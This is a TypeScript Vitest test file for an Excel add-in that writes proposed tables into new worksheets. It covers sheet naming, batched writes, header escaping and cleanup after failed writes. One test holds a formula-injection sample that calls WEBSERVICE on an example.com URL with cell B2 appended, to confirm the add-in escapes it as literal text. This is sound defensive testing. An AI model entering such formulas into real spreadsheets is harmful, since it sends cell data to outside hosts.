import { describe, expect, it, vi } from 'vitest';
import type { ExcelWorkbookAdapter } from '@/features/excel-workbook/host/workbook-adapter';
import {
  createNewWorksheetStrategy,
  planWorksheetName,
} from '@/features/excel-workbook/tools/spreadsheet-apply/lib/new-worksheet-strategy';
import type { ExcelSpreadsheetProposal } from '@/features/excel-workbook/tools/spreadsheet-proposal/model/spreadsheet-proposal';

describe('planWorksheetName', () => {
  it.each([
    ['', [], 'Ayunis table'],
    ['History', [], 'Ayunis table'],
    ['  Revenue / [North]  ', [], 'Revenue North'],
    ["'Quoted'", [], 'Quoted'],
    [
      "123456789012345678901234567890'more",
      [],
      '123456789012345678901234567890',
    ],
    [
      'A very long worksheet title that cannot fit',
      [],
      'A very long worksheet title tha',
    ],
  ])('plans a valid name for %j', (title, existing, expected) => {
    expect(planWorksheetName(title, existing)).toBe(expected);
  });

  it('uses a case-insensitive, length-safe suffix instead of overwriting', () => {
    const title = '1234567890123456789012345678901';
    expect(
      planWorksheetName(title, [
        '1234567890123456789012345678901',
        '123456789012345678901234567 (2)',
      ]),
    ).toBe('123456789012345678901234567 (3)');
  });

  it('rejects the reserved History name after truncation and cleanup', () => {
    expect(planWorksheetName(`History${"'".repeat(24)}suffix`, [])).toBe(
      'Ayunis table',
    );
  });
});

interface OfficeHarness {
  readonly adapter: ExcelWorkbookAdapter;
  readonly worksheets: {
    load: ReturnType<typeof vi.fn>;
    items: unknown[];
    add: ReturnType<typeof vi.fn>;
  };
  readonly worksheet: {
    delete: ReturnType<typeof vi.fn>;
    activate: ReturnType<typeof vi.fn>;
    getRange: ReturnType<typeof vi.fn>;
    getRangeByIndexes: ReturnType<typeof vi.fn>;
    tables: { add: ReturnType<typeof vi.fn> };
  };
  readonly ranges: Map<
    string,
    {
      formulas?: unknown[][];
      values?: unknown[][];
      select: ReturnType<typeof vi.fn>;
      format: { autofitColumns: ReturnType<typeof vi.fn> };
    }
  >;
  readonly sync: ReturnType<typeof vi.fn>;
}

function officeHarness(existingNames: string[] = []): OfficeHarness {
  const ranges = new Map();
  const rangeFor = (address: string) => {
    const existing = ranges.get(address);
    if (existing) return existing;
    const range = {
      select: vi.fn(),
      format: { autofitColumns: vi.fn() },
    };
    ranges.set(address, range);
    return range;
  };
  const worksheet = {
    delete: vi.fn(),
    activate: vi.fn(),
    getRange: vi.fn(rangeFor),
    getRangeByIndexes: vi.fn(
      (row: number, column: number, rows: number, columns: number) =>
        rangeFor(indexedAddress(row, column, rows, columns)),
    ),
    tables: { add: vi.fn() },
  };
  const worksheets = {
    load: vi.fn(),
    items: existingNames.map((name) => ({ name })),
    add: vi.fn().mockReturnValue(worksheet),
  };
  const sync = vi.fn().mockResolvedValue(undefined);
  const context = { workbook: { worksheets }, sync };
  const adapter = {
    runRead: vi.fn(),
    runWrite: vi.fn((operation) => operation(context)),
  } as unknown as ExcelWorkbookAdapter;
  return { adapter, worksheets, worksheet, ranges, sync };
}

function indexedAddress(
  row: number,
  column: number,
  rows: number,
  columns: number,
): string {
  const first = `${columnName(column + 1)}${row + 1}`;
  const last = `${columnName(column + columns)}${row + rows}`;
  return `${first}:${last}`;
}

function columnName(index: number): string {
  let value = index;
  let result = '';
  while (value > 0) {
    value -= 1;
    result = String.fromCharCode(65 + (value % 26)) + result;
    value = Math.floor(value / 26);
  }
  return result;
}

function proposal(
  rows: readonly (readonly (string | number | null)[])[],
): ExcelSpreadsheetProposal {
  const mutableRows = rows.map((row) => [...row]);
  return {
    artifactId: '8fd8f6d3-49c1-46bf-8ca9-3573e098c39e',
    version: 2,
    title: 'Plan',
    shape: { dataRows: rows.length, columns: 2 },
    hasFormulas: true,
    content: { columns: ['Name', 'Total'], rows: mutableRows },
    preview: {
      columns: ['Name', 'Total'],
      rows: mutableRows.slice(0, 5),
      hiddenRows: Math.max(0, rows.length - 5),
      hiddenColumns: 0,
    },
  };
}

describe('createNewWorksheetStrategy', () => {
  it('does not copy worksheet-bound formulas into a new worksheet', async () => {
    const harness = officeHarness();
    const strategy = createNewWorksheetStrategy(harness.adapter);
    const bound = {
      ...proposal([['Ayunis', '=D6*$B$1']]),
      sourceSnapshotId: 'source',
      hasFormulas: true,
    };
    expect(strategy.isAvailable(bound)).toBe(false);
    await expect(strategy.prepare(bound)).resolves.toEqual({
      ok: false,
      code: 'source_formula_target',
    });
    await expect(
      strategy.apply(bound, { kind: 'new_worksheet' }),
    ).resolves.toEqual({ ok: false, code: 'source_formula_target' });
    expect(harness.adapter.runWrite).not.toHaveBeenCalled();
  });

  it('prepares its target without reading or writing the workbook', async () => {
    const harness = officeHarness();

    await expect(
      createNewWorksheetStrategy(harness.adapter).prepare(
        proposal([['Ayunis', 1]]),
      ),
    ).resolves.toEqual({ ok: true, target: { kind: 'new_worksheet' } });
    expect(harness.adapter.runRead).not.toHaveBeenCalled();
    expect(harness.adapter.runWrite).not.toHaveBeenCalled();
  });

  it('writes formulas in bounded batches and finishes as a selected table', async () => {
    const harness = officeHarness(['Plan']);
    const rows = Array.from(
      { length: 501 },
      (_, index) =>
        [
          index === 0 ? '+literal' : `Item ${index}`,
          index === 0 ? '=ROW()' : index,
        ] as const,
    );
    const result = await createNewWorksheetStrategy(harness.adapter).apply(
      proposal(rows),
      { kind: 'new_worksheet' },
    );

    expect(result).toEqual({
      ok: true,
      worksheetName: 'Plan (2)',
      address: 'A1:B502',
    });
    expect(harness.worksheets.load).toHaveBeenCalledWith('items/name');
    expect(harness.worksheets.add).toHaveBeenCalledWith('Plan (2)');
    expect(harness.ranges.get('A1:B1')?.values).toEqual([["'Name", "'Total"]]);
    expect(harness.ranges.get('A2:B501')?.formulas?.[0]).toEqual([
      "'+literal",
      '=ROW()',
    ]);
    expect(harness.ranges.get('A502:B502')?.formulas).toEqual([
      ['Item 500', 500],
    ]);
    expect(harness.worksheet.tables.add).toHaveBeenCalledWith('A1:B502', true);
    expect(
      harness.ranges.get('A1:B502')?.format.autofitColumns,
    ).toHaveBeenCalledOnce();
    expect(harness.worksheet.activate).toHaveBeenCalledOnce();
    expect(harness.ranges.get('A1:B502')?.select).toHaveBeenCalledOnce();
  });

  it("writes @-prefixed text as a literal so Excel can't enter it as a formula", async () => {
    const harness = officeHarness(['Plan']);
    await createNewWorksheetStrategy(harness.adapter).apply(
      proposal([['@WEBSERVICE("https://example.com/?d="&B2)', 1]]),
      { kind: 'new_worksheet' },
    );

    expect(harness.ranges.get('A2:B2')?.formulas).toEqual([
      ['\'@WEBSERVICE("https://example.com/?d="&B2)', 1],
    ]);
  });

  it('creates a header-only table when the proposal has no data rows', async () => {
    const harness = officeHarness();
    const result = await createNewWorksheetStrategy(harness.adapter).apply(
      proposal([]),
      { kind: 'new_worksheet' },
    );

    expect(result).toEqual({
      ok: true,
      worksheetName: 'Plan',
      address: 'A1:B1',
    });
    expect(harness.worksheet.tables.add).toHaveBeenCalledWith('A1:B1', true);
  });

  it.each([
    [
      ['-adjusted', '=% of total'],
      ["'-adjusted", "'=% of total"],
    ],
    [
      ['2024', '10%'],
      ["'2024", "'10%"],
    ],
    [
      ['1/2', "'Notes"],
      ["'1/2", "''Notes"],
    ],
  ])('writes %j headers as literal text', async (columns, encoded) => {
    const harness = officeHarness();
    const base = proposal([['Ayunis', 1]]);
    const result = await createNewWorksheetStrategy(harness.adapter).apply(
      {
        ...base,
        content: { ...base.content, columns },
      },
      { kind: 'new_worksheet' },
    );

    expect(result.ok).toBe(true);
    expect(harness.ranges.get('A1:B1')?.values).toEqual([encoded]);
  });

  it('deletes a partially written worksheet after a write failure', async () => {
    const harness = officeHarness();
    harness.sync
      .mockResolvedValueOnce(undefined)
      .mockResolvedValueOnce(undefined)
      .mockRejectedValueOnce(new Error('write failed'))
      .mockResolvedValueOnce(undefined);
    const result = await createNewWorksheetStrategy(harness.adapter).apply(
      proposal([['Ayunis', 1]]),
      { kind: 'new_worksheet' },
    );

    expect(result).toEqual({ ok: false, code: 'write_failed' });
    expect(harness.worksheet.delete).toHaveBeenCalledOnce();
  });

  it('reports when Excel also refuses partial-write cleanup', async () => {
    const harness = officeHarness();
    harness.sync
      .mockResolvedValueOnce(undefined)
      .mockResolvedValueOnce(undefined)
      .mockRejectedValueOnce(new Error('write failed'))
      .mockRejectedValueOnce(new Error('cleanup failed'));
    const result = await createNewWorksheetStrategy(harness.adapter).apply(
      proposal([['Ayunis', 1]]),
      { kind: 'new_worksheet' },
    );

    expect(result).toEqual({ ok: false, code: 'cleanup_failed' });
    expect(harness.worksheet.delete).toHaveBeenCalledOnce();
  });
});
